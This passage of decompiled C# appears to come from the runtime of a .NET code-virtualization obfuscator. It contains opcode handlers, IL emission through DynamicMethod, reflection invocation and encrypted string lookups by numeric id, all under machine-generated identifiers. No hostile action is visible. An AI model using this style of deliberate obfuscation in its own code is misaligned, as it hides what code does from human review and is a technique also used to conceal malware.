			this._0008(fieldInfo);
			return fieldInfo;
		}
	}

	[Conditional("DEBUG")]
	public static void _0008(string _0008)
	{
	}

	private static void _0003_2004(_0005_200A _0008, global::_0005 _000E)
	{
		_0005_2009 obj = (_0005_2009)_0008._000E();
		if (double.IsNaN(obj._0008()) || double.IsInfinity(obj._0008()))
		{
			throw new OverflowException(_0006_001A._0008(588428255));
		}
		_0008._0003(obj);
	}

	private static void _0005_2002(_0005_200A _0008, global::_0005 _000E)
	{
		MethodBase methodBase = ((_000F_2001_2000)_0008._000E())._0008();
		_0008._0008(methodBase, _000E: false);
	}

	private static _0006 _0008(MethodBase _0008, bool _000E)
	{
		DynamicMethod dynamicMethod = null;
		if (dynamicMethod == null)
		{
			dynamicMethod = new DynamicMethod(string.Empty, global::_0003_2002._0008, new Type[2]
			{
				global::_0003_2002._0008,
				global::_0005_200A.m__0002_2004
			}, typeof(_0005_200A).Module, skipVisibility: true);
		}
		ILGenerator iLGenerator = dynamicMethod.GetILGenerator();
		ParameterInfo[] parameters = _0008.GetParameters();
		Type[] array = new Type[parameters.Length];
		bool flag = false;
		for (int i = 0; i < parameters.Length; i++)
		{
			Type type = parameters[i].ParameterType;
			if (type.IsByRef)
			{
				flag = true;
				type = type.GetElementType();
			}
			array[i] = type;
		}
		LocalBuilder[] array2 = new LocalBuilder[array.Length];
		if (array2.Length != 0)
		{
			dynamicMethod.InitLocals = true;
		}
		for (int j = 0; j < array.Length; j++)
		{
			array2[j] = iLGenerator.DeclareLocal(array[j]);
		}
		for (int k = 0; k < array.Length; k++)
		{
			iLGenerator.Emit(OpCodes.Ldarg_1);
			global::_0005_200A._0008(iLGenerator, k);
			iLGenerator.Emit(OpCodes.Ldelem_Ref);
			global::_0005_200A._0008(iLGenerator, array[k]);
			iLGenerator.Emit(OpCodes.Stloc, array2[k]);
		}
		if (flag)
		{
			iLGenerator.BeginExceptionBlock();
		}
		if (!_0008.IsStatic && !_0008.IsConstructor)
		{
			iLGenerator.Emit(OpCodes.Ldarg_0);
			Type declaringType = _0008.DeclaringType;
			if (declaringType.IsValueType)
			{
				iLGenerator.Emit(OpCodes.Unbox, declaringType);
				_000E = false;
			}
			else
			{
				_0006(iLGenerator, declaringType);
			}
		}
		for (int l = 0; l < array.Length; l++)
		{
			if (parameters[l].ParameterType.IsByRef)
			{
				iLGenerator.Emit(OpCodes.Ldloca_S, array2[l]);
			}
			else
			{
				iLGenerator.Emit(OpCodes.Ldloc, array2[l]);
			}
		}
		if (_0008.IsConstructor)
		{
			iLGenerator.Emit(OpCodes.Newobj, (ConstructorInfo)_0008);
			global::_0005_200A._000E(iLGenerator, _0008.DeclaringType);
		}
		else
		{
			MethodInfo methodInfo = (MethodInfo)_0008;
			if (!_000E || _0008.IsStatic)
			{
				iLGenerator.EmitCall(OpCodes.Call, methodInfo, null);
			}
			else
			{
				iLGenerator.EmitCall(OpCodes.Callvirt, methodInfo, null);
			}
			if (methodInfo.ReturnType == global::_0005_200A.m__0002_2001)
			{
				iLGenerator.Emit(OpCodes.Ldnull);
			}
			else
			{
				global::_0005_200A._000E(iLGenerator, methodInfo.ReturnType);
			}
		}
		if (flag)
		{
			LocalBuilder local = iLGenerator.DeclareLocal(global::_0003_2002._0008);
			iLGenerator.Emit(OpCodes.Stloc, local);
			iLGenerator.BeginFinallyBlock();
			for (int m = 0; m < array.Length; m++)
			{
				if (parameters[m].ParameterType.IsByRef)
				{
					iLGenerator.Emit(OpCodes.Ldarg_1);
					global::_0005_200A._0008(iLGenerator, m);
					iLGenerator.Emit(OpCodes.Ldloc, array2[m]);
					if (array2[m].LocalType.IsValueType || global::_0003_2002._0008(array2[m].LocalType).IsGenericParameter)
					{
						iLGenerator.Emit(OpCodes.Box, array2[m].LocalType);
					}
					iLGenerator.Emit(OpCodes.Stelem_Ref);
				}
			}
			iLGenerator.EndExceptionBlock();
			iLGenerator.Emit(OpCodes.Ldloc, local);
		}
		iLGenerator.Emit(OpCodes.Ret);
		return (_0006)dynamicMethod.CreateDelegate(typeof(_0006));
	}

	private static void _0006_200A(_0005_200A _0008, global::_0005 _000E)
	{
		throw new NotSupportedException(_0006_001A._0008(588427809));
	}

	private static void _000F(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E();
	}

	private static void _0003_200A_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008_2001(_0008: true);
	}

	private static void _0008_2009(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E_2001(_0008: false);
	}

	private void _000F()
	{
		_0005(_0008: false);
	}

	private void _000F_2001(bool _0008)
	{
		global::_0005 obj = _000E();
		bool flag = IntPtr.Size == 4;
		IntPtr intPtr;
		switch (obj._0008())
		{
		case 1:
		{
			int value = ((global::_000F)obj)._0008();
			intPtr = ((!_0008) ? new IntPtr(value) : new IntPtr(value));
			break;
		}
		case 13:
		{
			long num = ((_000E_2009)obj)._0008();
			intPtr = ((!flag) ? ((!_0008) ? new IntPtr(num) : new IntPtr(num)) : ((!_0008) ? new IntPtr((int)num) : new IntPtr(checked((int)num))));
			break;
		}
		case 8:
		{
			double num2 = ((_0005_2009)obj)._0008();
			intPtr = ((!flag) ? ((!_0008) ? new IntPtr((long)num2) : new IntPtr(checked((long)num2))) : ((!_0008) ? new IntPtr((int)num2) : new IntPtr(checked((int)num2))));
			break;
		}
		case 19:
			intPtr = ((!_0008) ? new IntPtr((long)Convert.ToUInt64(((_0008_0003)obj)._0008())) : new IntPtr(checked((long)Convert.ToUInt64(((_0008_0003)obj)._0008()))));
			break;
		default:
			throw new InvalidOperationException();
		}
		_0005_2003 obj2 = new _0005_2003();
		obj2._0008(intPtr);
		_0003(obj2);
	}

	private static void _0005_200A_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(typeof(float));
	}

	private static void _0005_2007_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		FieldInfo fieldInfo = _0008._0008(num);
		global::_0005 obj = global::_0005._0008(_0008._000E()._0005_2008_2006_2000_0008(), fieldInfo.FieldType);
		fieldInfo.SetValue(null, obj._0005_2008_2006_2000_0008());
	}

	private void _0008(Stream _0008, long _000E, string _0006)
	{
		int num = this._0008();
		_0005_2005 obj = new _0005_2005(_0008, num);
		this.m__0002_2008 = new _0003_2001_2000(obj);
		if (_0006 != null)
		{
			_000E = this._0008(_0006);
		}
		global::_0008_2001 obj2 = this.m__0002_2008._0008();
		lock (obj2)
		{
			obj2._0008_2001_2008_2006_2000_0008(_000E, 0);
			this._0008(this.m__0002_2008);
			this.m__0008_200A = this._0008(this.m__0002_2008);
			this.m__0006_200A = global::_0005_200A._0008(this.m__0002_2008);
			this.m__0005_2001 = global::_0005_200A._0008(this.m__0002_2008);
		}
		_0008_2001();
	}

	private static void _0008_200A_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(((_0008_2006)_000E)._0008());
	}

	private void _0006(global::_0005 _0008)
	{
		int num = ((global::_000F)_0008)._0008();
		MethodBase methodBase = this._0008(num);
		Type declaringType = methodBase.DeclaringType;
		ParameterInfo[] parameters = methodBase.GetParameters();
		int num2 = parameters.Length;
		object[] array = new object[num2];
		Dictionary<int, global::_0003_2001> dictionary = new Dictionary<int, global::_0003_2001>();
		for (int num3 = num2 - 1; num3 >= 0; num3--)
		{
			global::_0005 obj = _000E();
			if (obj is global::_0003_2001 obj2)
			{
				dictionary.Add(num3, obj2);
				obj = this._0008(obj2);
			}
			if (obj._0008() != null)
			{
				obj = global::_0005._0008(null, obj._0008())._0005_2008_2006_2000_0008(obj);
			}
			global::_0005 obj3 = global::_0005._0008(null, parameters[num3].ParameterType)._0005_2008_2006_2000_0008(obj);
			array[num3] = obj3._0005_2008_2006_2000_0008();
		}
		object obj4;
		try
		{
			obj4 = _000E(methodBase, null, array, _0003: false);
		}
		catch (TargetInvocationException ex)
		{
			Exception ex2 = ex.InnerException ?? ex;
			this._0008((object)ex2);
			return;
		}
		foreach (KeyValuePair<int, global::_0003_2001> item in dictionary)
		{
			this._0008(item.Value, global::_0005._0008(array[item.Key], null));
		}
		_0003(global::_0005._0008(obj4, declaringType));
	}

	private static void _0002_200A_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0008(obj._0005_2008_2006_2000_0008());
	}

	private static global::_0005 _000E(global::_0005 _0008, global::_0005 _000E, bool _0006)
	{
		if (!_0006)
		{
			long num = ((_000E_2009)_0008)._0008();
			long num2 = ((_000E_2009)_000E)._0008();
			return new _000E_2009(num / num2);
		}
		long num3 = ((_000E_2009)_0008)._0008();
		ulong num4 = (ulong)((_000E_2009)_000E)._0008();
		return new _000E_2009((long)((ulong)num3 / num4));
	}

	private static void _0002_2001_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private int _000E()
	{
		return 1798900372;
	}

	private static void _000F_2005_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(byte));
	}

	private static void _0008(ILGenerator _0008, Type _000E)
	{
		if (_000E.IsValueType || global::_0003_2002._0008(_000E).IsGenericParameter)
		{
			_0008.Emit(OpCodes.Unbox_Any, _000E);
		}
		else
		{
			_0006(_0008, _000E);
		}
	}

	private bool _0008(_0006_2000 _0008)
	{
		if (!_0008._0008().IsInitOnly)
		{
			return true;
		}
		if (_0008._0008().IsStatic != this.m__0008_200A._0008())
		{
			return false;
		}
		if (this.m__0008_200A._0008() && this.m__0008_200A._0008() != _0006_001A._0008(588428853))
		{
			return false;
		}
		Type type = _0008._0008().DeclaringType;
		if (type.IsGenericType)
		{
			type = type.GetGenericTypeDefinition();
		}
		return this._0008(this.m__0008_200A._0008(), _000E: true) == type;
	}

	private static void _0008_2003_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private void _0008(object _0008, uint _000E)
	{
		bool flag = _0008 != null;
		this.m__0003_2004 = _0008;
		if (flag)
		{
			this.m__0008.Clear();
		}
		this.m__0006_2006 = flag;
		if (!flag)
		{
			this.m__0008.Push(new _000E(_000E));
		}
		_000E_2005[] array = this.m__0006_200A;
		foreach (_000E_2005 obj in array)
		{
			if (!global::_0005_200A._0008(this.m__0008_2001, obj._000E(), obj._0006()))
			{
				continue;
			}
			switch (obj._000E())
			{
			case 2:
				if (flag || !global::_0005_200A._0008(_000E, obj._000E(), obj._0006()))
				{
					this.m__0008.Push(new _000E(obj._0008()));
				}
				break;
			case 1:
				if (flag)
				{
					this.m__0008.Push(new _000E(obj._0008()));
				}
				break;
			case 4:
				if (flag)
				{
					this.m__0008.Push(new _000E(obj._0003(), _0008));
				}
				break;
			case 0:
				if (flag)
				{
					Type type = _0008.GetType();
					Type type2 = this._0008(obj._0008(), _000E: true);
					if (type == type2 || type.IsSubclassOf(type2))
					{
						this.m__0008.Push(new _000E(obj._0008(), _0008));
						this.m__0006_2006 = false;
					}
				}
				break;
			}
		}
		_0003();
	}

	private global::_0005 _000E(global::_0005 _0008, global::_0005 _000E)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				int num = ((global::_000F)_0008)._0008();
				int num2 = ((global::_000F)_000E)._0008();
				return new global::_000F(num ^ num2);
			}
			if (_000E._0008() == 19)
			{
				int num3 = ((global::_000F)_0008)._0008();
				Type underlyingType = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
				{
					long num4 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
					return new _000E_2009(num3 ^ num4);
				}
				int num5 = Convert.ToInt32(_000E._0005_2008_2006_2000_0008());
				return new global::_000F(num3 ^ num5);
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 13)
			{
				long num6 = ((_000E_2009)_0008)._0008();
				long num7 = ((_000E_2009)_000E)._0008();
				return new _000E_2009(num6 ^ num7);
			}
			if (_000E._0008() == 19)
			{
				int num8 = ((global::_000F)_0008)._0008();
				long num9 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
				return new _000E_2009(num8 ^ num9);
			}
		}
		if (_0008._0008() == 19)
		{
			if (_000E._0008() == 1)
			{
				int num10 = ((global::_000F)_000E)._0008();
				Type underlyingType2 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
				if (underlyingType2 == typeof(long) || underlyingType2 == typeof(ulong))
				{
					return new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008()) ^ num10);
				}
				return new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008()) ^ num10);
			}
			if (_000E._0008() == 13)
			{
				long num11 = Convert.ToInt64(_0008._0005_2008_2006_2000_0008());
				long num12 = ((_000E_2009)_000E)._0008();
				return new _000E_2009(num11 ^ num12);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType3 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
				Type underlyingType4 = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType3 == typeof(long) || underlyingType3 == typeof(ulong) || underlyingType4 == typeof(long) || underlyingType4 == typeof(ulong))
				{
					long num13 = Convert.ToInt64(_0008._0005_2008_2006_2000_0008());
					long num14 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
					return new _000E_2009(num13 ^ num14);
				}
				int num15 = Convert.ToInt32(_0008._0005_2008_2006_2000_0008());
				int num16 = Convert.ToInt32(_000E._0005_2008_2006_2000_0008());
				return new global::_000F(num15 ^ num16);
			}
		}
		throw new InvalidOperationException();
	}

	private static void _000F_200A(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000F_2001(_0008: false);
	}

	private static void _000E_2003_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		bool num2 = (num & int.MinValue) != 0;
		bool flag = (num & 0x40000000) != 0;
		num &= 0x3FFFFFFF;
		if (num2)
		{
			_0008._0008(num, null, null, flag);
			return;
		}
		_0003_2009 obj = (_0003_2009)_0008._0008(num)._0008();
		_0008._0008(obj);
	}

	private void _0002(int _0008)
	{
		_0002_2001 obj = new _0002_2001();
		obj._0008(_0008);
		_0003(obj);
	}

	private static void _0002_200A_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (_0003(_0008._000E(), obj))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0002_2004(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005();
	}

	private global::_0005 _000E(global::_0005 _0008)
	{
		if (_0008._0008() == 1)
		{
			int num = ((global::_000F)_0008)._0008();
			global::_000F obj = new global::_000F();
			obj._0008(~num);
			return obj;
		}
		if (_0008._0008() == 13)
		{
			long num2 = ((_000E_2009)_0008)._0008();
			_000E_2009 obj2 = new _000E_2009();
			obj2._0008(~num2);
			return obj2;
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
			{
				return new _000E_2009(~Convert.ToInt64(_0008._0005_2008_2006_2000_0008()));
			}
			return new global::_000F(~Convert.ToInt32(_0008._0005_2008_2006_2000_0008()));
		}
		throw new InvalidOperationException();
	}

	private static void _0003_200A(_0005_200A _0008, global::_0005 _000E)
	{
		throw new NotSupportedException(_0006_001A._0008(588427982));
	}

	private static void _0008_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(_000E);
	}

	private global::_0005[] _0008()
	{
		_0008_2007[] array = this.m__0008_200A._0008();
		int num = array.Length;
		global::_0005[] array2 = new global::_0005[num];
		for (int i = 0; i < num; i++)
		{
			array2[i] = global::_0005._0008(null, _0008(array[i]._0008(), _000E: false));
		}
		return array2;
	}

	private static void _000E_200B(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002(((_0002_2001_2000)_000E)._0008());
	}

	private void _0008(global::_0005 _0008)
	{
		global::_000F obj = (global::_000F)_0008;
		MethodBase methodBase = this._0008(obj._0008());
		if (this.m__0006 != null)
		{
			ParameterInfo[] parameters = methodBase.GetParameters();
			Type[] array = new Type[parameters.Length];
			int num = 0;
			ParameterInfo[] array2 = parameters;
			foreach (ParameterInfo parameterInfo in array2)
			{
				array[num++] = parameterInfo.ParameterType;
			}
			MethodInfo method = this.m__0006.GetMethod(methodBase.Name, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.InvokeMethod | BindingFlags.GetProperty | BindingFlags.SetProperty, null, array, null);
			if (method != null)
			{
				methodBase = method;
			}
			this.m__0006 = null;
		}
		this._0008(methodBase, _000E: true);
	}

	private static void _000E_2008_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(_0008: true, _000E: false);
	}

	private static void _0003_2008_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		IntPtr intPtr = checked(obj._0008() switch
		{
			1 => new IntPtr((uint)((global::_000F)obj)._0008()), 
			13 => new IntPtr((long)(ulong)((_000E_2009)obj)._0008()), 
			19 => new IntPtr((long)Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => new IntPtr((long)((_0005_2009)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		});
		_0005_2003 obj2 = new _0005_2003();
		obj2._0008(intPtr);
		_0008._0003(obj2);
	}

	private static void _0008(Exception _0008)
	{
		ExceptionDispatchInfo.Capture(_0008).Throw();
	}

	private static void _0008_2007_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006_2001(_0008: true);
	}

	private static void _000E_200A_2000(_0005_200A _0008, global::_0005 _000E)
	{
	}

	private void _0006(bool _0008, bool _000E)
	{
		global::_0005 obj = this._000E();
		global::_0005 obj2 = this._000E();
		_0003(_0003(obj2, obj, _0008, _000E));
	}

	private static void _000E_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(new global::_000F(checked(obj._0008() switch
		{
			1 => (short)(uint)((global::_000F)obj)._0008(), 
			13 => (short)(ulong)((_000E_2009)obj)._0008(), 
			19 => (short)Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			8 => (short)((_0005_2009)obj)._0008(), 
			0 => (IntPtr.Size != 4) ? ((short)(ulong)(long)((_0005_2003)obj)._0008()) : ((short)(uint)(int)((_0005_2003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		})));
	}

	private static void _000F_2003_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003_2001(_0008: false);
	}

	private static void _0005_2004_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(5);
	}

	private void _0006()
	{
		if (this.m__0008_200A._0008())
		{
			Type type = _0008(this.m__0008_200A._0008(), _000E: false);
			if (type != null)
			{
				RuntimeHelpers.RunClassConstructor(type.TypeHandle);
			}
		}
	}

	private void _0008(MethodBase _0008, bool _000E)
	{
		bool flag = !_000E && this._0008(_0008);
		if (flag && global::_0005_200A._0005._0008)
		{
			_0008 = global::_0005_200A._0008_2001._0008(this, this.m__0008_200A, _0008, _000E);
		}
		ParameterInfo[] parameters = _0008.GetParameters();
		int num = parameters.Length;
		global::_0005[] array = new global::_0005[num];
		object[] array2 = new object[num];
		_000F_2001 obj = default(_000F_2001);
		try
		{
			this._0008(ref obj, _0008, _000E);
			for (int num2 = num - 1; num2 >= 0; num2--)
			{
				global::_0005 obj2 = (array[num2] = this._000E());
				if (obj2 is global::_0003_2001 obj3)
				{
					obj2 = this._0008(obj3);
				}
				if (obj2._0008() != null)
				{
					obj2 = global::_0005._0008(null, obj2._0008())._0005_2008_2006_2000_0008(obj2);
				}
				global::_0005 obj4 = global::_0005._0008(null, parameters[num2].ParameterType)._0005_2008_2006_2000_0008(obj2);
				array2[num2] = obj4._0005_2008_2006_2000_0008();
			}
			global::_0005 obj5 = null;
			if (!_0008.IsStatic)
			{
				obj5 = this._000E();
				if (obj5 != null && obj5._0008() != null)
				{
					obj5 = global::_0005._0008(null, obj5._0008())._0005_2008_2006_2000_0008(obj5);
				}
			}
			object obj6 = null;
			object obj7 = null;
			try
			{
				if (_0008.IsConstructor)
				{
					obj6 = Activator.CreateInstance(_0008.DeclaringType, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic, null, array2, null);
					if (!(obj5 is global::_0003_2001))
					{
						throw new InvalidOperationException();
					}
					obj7 = obj6;
				}
				else
				{
					if (obj5 != null)
					{
						global::_0005 obj8 = obj5;
						if (obj5 is global::_0003_2001 obj9)
						{
							obj8 = this._0008(obj9);
						}
						obj7 = obj8._0005_2008_2006_2000_0008();
					}
					try
					{
						if (!this._0008(_0008, obj7, ref obj6, array2))
						{
							if (_000E && !_0008.IsStatic && obj7 == null)
							{
								throw new NullReferenceException();
							}
							if (!this._0008(_0008, obj7, array, array2, _000E, ref obj6))
							{
								MethodBase methodBase = _0008;
								object obj10 = obj7;
								if (flag && !global::_0005_200A._0005._0008)
								{
									obj10 = global::_0005_200A._0008_2004._0008(obj7, _0008, out var methodInfo);
									methodBase = methodInfo;
								}
								obj6 = global::_0005_200A._000E(methodBase, obj10, array2, _000E);
							}
						}
					}
					catch (TargetInvocationException ex)
					{
						Exception ex2 = ex.InnerException ?? ex;
						this._0008((object)ex2);
					}
				}
			}
			finally
			{
				for (int i = 0; i < array.Length; i++)
				{
					if (array[i] is global::_0003_2001 obj11)
					{
						object obj12 = array2[i];
						this._0008(obj11, global::_0005._0008(obj12, null));
					}
				}
				if (obj7 != null && obj5 is global::_0003_2001 obj13)
				{
					bool flag2 = true;
					if (obj13 is _0006_2000 obj14)
					{
						flag2 = this._0008(obj14);
					}
					if (flag2)
					{
						this._0008(obj13, global::_0005._0008(obj7, _0008.DeclaringType));
					}
				}
			}
			MethodInfo methodInfo2 = _0008 as MethodInfo;
			if (methodInfo2 != null)
			{
				Type returnType = methodInfo2.ReturnType;
				if (returnType != global::_0005_200A.m__0002_2001)
				{
					_0003(global::_0005._0008(obj6, returnType));
				}
			}
		}
		finally
		{
			this._0008(ref obj);
		}
	}

	private void _0008(_000E_2004_2000 _0008)
	{
		if (_000E() && !this.m__0008_200A._000E() && _0008._000E() && !_0008._0006())
		{
			string text = this._0008(_0008);
			throw _000E(this._0008(this.m__0008_200A), text);
		}
	}

	private static void _0003_2004_2000(_0005_200A _0008, global::_0005 _000E)
	{
		throw new NotSupportedException(_0006_001A._0008(588428819));
	}

	private static void _0005_2004(_0005_200A _0008, global::_0005 _000E)
	{
		throw new NotSupportedException(_0006_001A._0008(588428164));
	}

	private static void _0006_2005(_0005_200A _0008, global::_0005 _000E)
	{
		_0002_2006 obj = global::_0005_200A._0008(_0008);
		global::_0008_2001 obj2 = _0008.m__000E_2001._0008();
		long num = _0008._000E();
		byte[] array = new _0006_200A(obj._0006_2004_2008_2006_2000_0008(), obj._0006_2004_2008_2006_2000_0008())._0008(obj2, obj);
		_0003_2001 obj3 = new _0003_2001
		{
			_0008 = obj,
			_0003 = num
		};
		obj._000E(global::_000E_200A._000E(array.Length) - array.Length);
		obj3._000E = new _0003_2001_2000(obj3._0006 = new global::_000E_2001(array, 0, array.Length, _0003: false));
		_0008._0008().Push(obj3);
		_0008._0008(obj3);
	}

	private void _0002(bool _0008)
	{
		global::_0005 obj = _000E();
		sbyte b = obj._0008() switch
		{
			1 => (!_0008) ? ((sbyte)((global::_000F)obj)._0008()) : checked((sbyte)((global::_000F)obj)._0008()), 
			13 => (!_0008) ? ((sbyte)((_000E_2009)obj)._0008()) : checked((sbyte)((_000E_2009)obj)._0008()), 
			19 => (!_0008) ? ((sbyte)Convert.ToUInt64(((_0008_0003)obj)._0008())) : checked((sbyte)Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => (!_0008) ? ((sbyte)((_0005_2009)obj)._0008()) : checked((sbyte)((_0005_2009)obj)._0008()), 
			0 => (IntPtr.Size != 4) ? ((!_0008) ? ((sbyte)(long)((_0005_2003)obj)._0008()) : checked((sbyte)(long)((_0005_2003)obj)._0008())) : ((!_0008) ? ((sbyte)(int)((_0005_2003)obj)._0008()) : checked((sbyte)(int)((_0005_2003)obj)._0008())), 
			_ => throw new InvalidOperationException(), 
		};
		global::_000F obj2 = new global::_000F();
		obj2._0008(b);
		_0003(obj2);
	}

	private static void _0008_2005(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(0);
	}

	private static void _0003_2003_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		long num2 = _0008._0008();
		Array array = (Array)_0008._000E()._0005_2008_2006_2000_0008();
		_0002_2004_2000 obj = new _0002_2004_2000();
		obj._0008(array);
		obj._0008(type);
		obj._0008(num2);
		_0008._0003(obj);
	}

	private static byte[] _0008(_0003_2001_2000 _0008)
	{
		int num = _0008._0002();
		byte[] array = new byte[num];
		_0008._0008(array, 0, num);
		return array;
	}

	private static void _0005_200A(_0005_200A _0008, global::_0005 _000E)
	{
		if (_0008.m__0003_2004 == null)
		{
			throw new InvalidOperationException();
		}
		_0008._0008(_0008.m__0003_2004);
	}

	private static void _0008(object _0008)
	{
		throw _0008;
	}

	private void _0008()
	{
		this.m__000F_2004 = null;
		this.m__0003_2006 = null;
		this.m__0008_2004.Clear();
	}

	private static bool _0008()
	{
		return false;
	}

	private static void _0006_2008_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(((_0008_2006)_000E)._0008());
	}

	private static void _0006_2008(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private static void _0005_2008(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(_0008: true, _000E: true);
	}

	private static void _0006_2007_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(_0008: false);
	}

	private global::_0003 _0008(int _0008)
	{
		if (this.m__0002_2008 == null)
		{
			throw new InvalidOperationException();
		}
		lock (this.m__0002_2008._0008())
		{
			this.m__0002_2008._0008()._0008_2001_2008_2006_2000_0008(_0008, 0);
			global::_0003 obj = new global::_0003();
			obj._0008(this.m__0002_2008._0008());
			if (obj._0008() == 0)
			{
				obj._0008(this.m__0002_2008._0002());
			}
			else
			{
				obj._0008(this._0008(this.m__0002_2008));
			}
			return obj;
		}
	}

	private void _0005_2001(bool _0008)
	{
		global::_0005 obj = _000E();
		global::_0005 obj2 = _000E();
		_0003(this._0008(obj2, obj, _0008));
	}

	private static string _0008(string _0008, string _000E)
	{
		string fullName = typeof(_0005_200A).Assembly.FullName;
		return _0006_001A._0008(588428014) + _0008 + _0006_001A._0008(588428028) + _000E + _0006_001A._0008(588427914) + Environment.NewLine + Environment.NewLine + _0006_001A._0008(588427931) + fullName + _0006_001A._0008(588427946);
	}

	public static object _0008(Type _0008)
	{
		if (_0008.IsValueType)
		{
			return Activator.CreateInstance(_0008);
		}
		return null;
	}

	private static void _000E_2009(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(6);
	}

	private static void _000F_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(_0008: false, _000E: false);
	}

	private static void _0008_200A(_0005_200A _0008, global::_0005 _000E)
	{
		Thread.MemoryBarrier();
	}

	private static void _0008_2005_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(double));
	}

	private static void _0003_2006(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(global::_0003_2002._0008);
	}

	private static void _0002_2003_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0002_2001_2000 obj = (_0002_2001_2000)_000E;
		_000F_2000 obj2 = new _000F_2000();
		obj2._0008(_0008.m__0005_200A[obj._0008()]);
		_0008._0003(obj2);
	}

	private static void _0008_2001_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private MethodBase _0008(_0008_200B _0008)
	{
		Type type = this._0008(_0008._0008()._0008(), _000E: false);
		BindingFlags bindingAttr = global::_0005_200A._0008(_0008._0008());
		Type[] array = null;
		global::_0003[] array2 = _0008._000E();
		if (array2 != null)
		{
			array = new Type[array2.Length];
			for (int i = 0; i < array.Length; i++)
			{
				global::_0003 obj = array2[i];
				if (obj != null)
				{
					array[i] = this._0008(obj._0008(), _000E: true);
				}
			}
		}
		MemberInfo[] member = type.GetMember(_0008._0008(), MemberTypes.Method, bindingAttr);
		MethodInfo methodInfo = null;
		int num = -1;
		MemberInfo[] array3 = member;
		for (int j = 0; j < array3.Length; j++)
		{
			MethodInfo methodInfo2 = (MethodInfo)array3[j];
			if (this._0008(methodInfo2, _0008, array, out var num2) && num2 > num)
			{
				methodInfo = methodInfo2;
				num = num2;
			}
		}
		if (methodInfo == null)
		{
			throw new Exception(string.Format(_0006_001A._0008(588428647), type.Name, _0008._0008()));
		}
		return methodInfo.MakeGenericMethod(array);
	}

	private static void _0006_200B_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0002_2001_2000 obj = (_0002_2001_2000)_000E;
		_0008._0008((int)obj._0008());
	}

	private static object _0008(MethodBase _0008, object _000E, object[] _0006, bool _0003)
	{
		_0008 obj = new _0008(_0008, _0003);
		_0006 obj2 = global::_0005_200A._0008(obj);
		if (obj2 == null)
		{
			bool flag;
			lock (global::_0005_200A.m__0006_2008)
			{
				global::_0005_200A.m__0006_2008.TryGetValue(_0008, out var value);
				flag = value >= 50;
				if (!flag)
				{
					global::_0005_200A.m__0006_2008[_0008] = value + 1;
				}
			}
			if (!flag && (_0003 || _000E != null || _0008.IsStatic || _0008.IsConstructor) && !global::_0005_200A._0008(_0008) && (_0008.CallingConvention & CallingConventions.Any) != CallingConventions.VarArgs)
			{
				return global::_0005_200A._0008(_0008, _000E, _0006);
			}
